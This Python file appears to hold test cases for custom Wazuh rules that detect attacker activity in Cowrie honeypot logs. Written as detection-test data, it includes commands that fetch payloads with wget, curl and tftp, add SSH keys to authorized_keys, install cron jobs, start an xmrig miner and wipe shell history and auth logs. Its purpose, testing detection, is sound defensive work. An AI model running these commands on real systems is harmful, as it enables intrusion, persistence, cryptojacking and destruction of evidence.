"""Cases for the real Wazuh rule engine.

FIRES: rule id -> log sequences whose LAST line must raise exactly that rule.
QUIET: rule id -> log sequences in which that rule must never fire.
"""

import json

BRUTE, AFTER, DISCOVERY, DOWNLOAD = 100110, 100120, 100130, 100140
KEYS, CRON, MINER, CLEARING = 100150, 100160, 100170, 100180


def event(eventid, ip="192.0.2.9", protocol="ssh", **fields):
    return json.dumps(
        {
            "session": "0123456789ab",
            "protocol": protocol,
            "src_ip": ip,
            "src_port": 40000,
            "dst_ip": "192.0.2.200",
            "dst_port": 2222,
            **fields,
            "eventid": eventid,
            "sensor": "test",
            "uuid": "00000000-0000-0000-0000-000000000000",
            "timestamp": "2026-01-01T00:00:00.000000Z",
            "message": "test",
        }
    )


def fail(n=1, ip="192.0.2.9", protocol="ssh"):
    line = event("cowrie.login.failed", ip, protocol, username="root", password="x")
    return [line] * n


def success(ip="192.0.2.9"):
    return [event("cowrie.login.success", ip, username="root", password="y")]


def run(command):
    return [event("cowrie.command.input", input=command)]


FIRES = {
    BRUTE: [fail(8), fail(8, protocol="telnet"), fail(5) + fail(3, ip="192.0.2.77") + fail(3)],
    # Includes counts around the brute-force threshold, where the failures have
    # already been used by another correlation rule.
    AFTER: [fail(n) + success() for n in (3, 7, 8, 9, 16, 17)],
    DISCOVERY: [
        run("uname -a"),
        run("cd /tmp && /bin/uname -s -m"),
        run("cat /proc/cpuinfo | grep model"),
        run("sudo nproc"),
        run("echo x; cat /etc/os-release"),
        run("X=$(uname -m)"),
        run("cd /tmp\nuname -a\nls"),
    ],
    DOWNLOAD: [
        run("wget http://192.0.2.10/a.sh"),
        run("cd /tmp; curl -fsSL https://example.com/x -o x"),
        run("/bin/busybox tftp -g -r a 192.0.2.10"),
        run("WGET=1; /usr/bin/wget -q example.com/a"),
        run("x=`curl 192.0.2.10:8080/a`"),
        run("#!/bin/sh\ncd /tmp\nwget http://192.0.2.10/a"),
        run("cd /tmp\r\ncurl http://192.0.2.10/a"),
        run("if true; then wget http://192.0.2.10/a; fi"),
        run('sh -c "wget http://192.0.2.10/a"'),
        run("#" + "x" * 50_000 + ";wget http://192.0.2.10/a"),
    ],
    KEYS: [
        run('echo "ssh-rsa AAAA x" >> ~/.ssh/authorized_keys'),
        run("cd ~ && mkdir -p .ssh && echo ssh-rsa>.ssh/authorized_keys"),
        run("echo k | tee -a /root/.ssh/authorized_keys"),
        run("mv /tmp/k /root/.ssh/authorized_keys"),
        run("mv /tmp/k ~/.ssh/authorized_keys\nls"),
    ],
    CRON: [
        run('(crontab -l; echo "* * * * * /tmp/a") | crontab -'),
        run('echo "* * * * * root /tmp/a" > /etc/cron.d/x'),
        run("crontab /tmp/jobs"),
        run("ls\ncrontab /tmp/jobs\nls"),
        run("echo x >> /var/spool/cron/crontabs/root"),
        run("cp /tmp/a /etc/cron.hourly/a"),
    ],
    MINER: [
        run("./xmrig -o 192.0.2.10:3333"),
        run("./a --url=stratum+tcp://pool.example.com:3333"),
        run("/tmp/kdevtmpfsi &"),
    ],
    CLEARING: [
        run("history -c"),
        run("ls\nhistory -c"),
        run("rm -rf ~/.bash_history"),
        run("cat /dev/null > /var/log/wtmp"),
        run("ln -sf /dev/null ~/.bash_history"),
        run("truncate -s 0 /var/log/auth.log"),
    ],
}

QUIET = {
    BRUTE: [
        fail(7),
        # Twelve failures, but never eight from one address.
        fail(6) + fail(6, ip="192.0.2.77"),
        success() * 10,
    ],
    AFTER: [
        success(),
        fail(2) + success(),
        fail(6, ip="192.0.2.77") + success(),
        fail(12),
    ],
    DISCOVERY: [run("echo uname"), run("ls /etc"), run("cat /etc/hostname"), run("./uname-x")],
    DOWNLOAD: [run("wget --help"), run("which curl"), run("echo wget"), run("ls curl.txt")],
    KEYS: [
        run("cat ~/.ssh/authorized_keys"),
        run("ls -la ~/.ssh"),
        run("grep x authorized_keys 2>/dev/null"),
        run("cp ~/.ssh/authorized_keys /tmp/backup"),
    ],
    CRON: [run("crontab -l"), run("ls /etc/cron.d"), run("cat /etc/crontab"), run("crontab -r")],
    MINER: [run("ps aux"), run("./determiner"), run("cat randomxyz.txt")],
    CLEARING: [
        run("history"),
        run("tail /var/log/auth.log"),
        run("echo x >> /var/log/app.log"),
        run("rm /tmp/a"),
        run("rm /tmp/a\ncat /var/log/syslog"),
        run("cat ~/.bash_history"),
    ],
}

# One log line raises one alert, and the highest level wins.
PRIORITY = [
    (MINER, run("wget http://192.0.2.10/xmrig; history -c")),
    (KEYS, run("uname -a; echo k >> ~/.ssh/authorized_keys; history -c")),
    (DOWNLOAD, run("uname -a; wget http://192.0.2.10/a; rm ~/.bash_history")),
]

# Long lines built to make a careless pattern backtrack for seconds. 18 KB is
# enough to show it and fits the 64 KB limit of the logtest socket.
SLOW = [
    (unit * (18_000 // len(unit)))
    for unit in (
        "rm ", "cp ", "cat ", "ln ", "wget ", "wget a.", "sudo ", "> ", ">", "of=", "\n", "(;",
        "tee ", "grep ", "1.1.1.", "/a", "crontab ", "sed -i ", "journalctl ", "; ", "\t",
    )
]  # fmt: skip

# The commands only count as commands. Text an attacker puts elsewhere does not.
NOT_COMMANDS = [
    [event("cowrie.login.failed", username="wget http://192.0.2.10/a", password="history -c")],
    [event("cowrie.client.version", version="xmrig stratum+tcp://x")],
    ["{not json"],
    [json.dumps({"eventid": "other.app", "input": "xmrig"})],
]
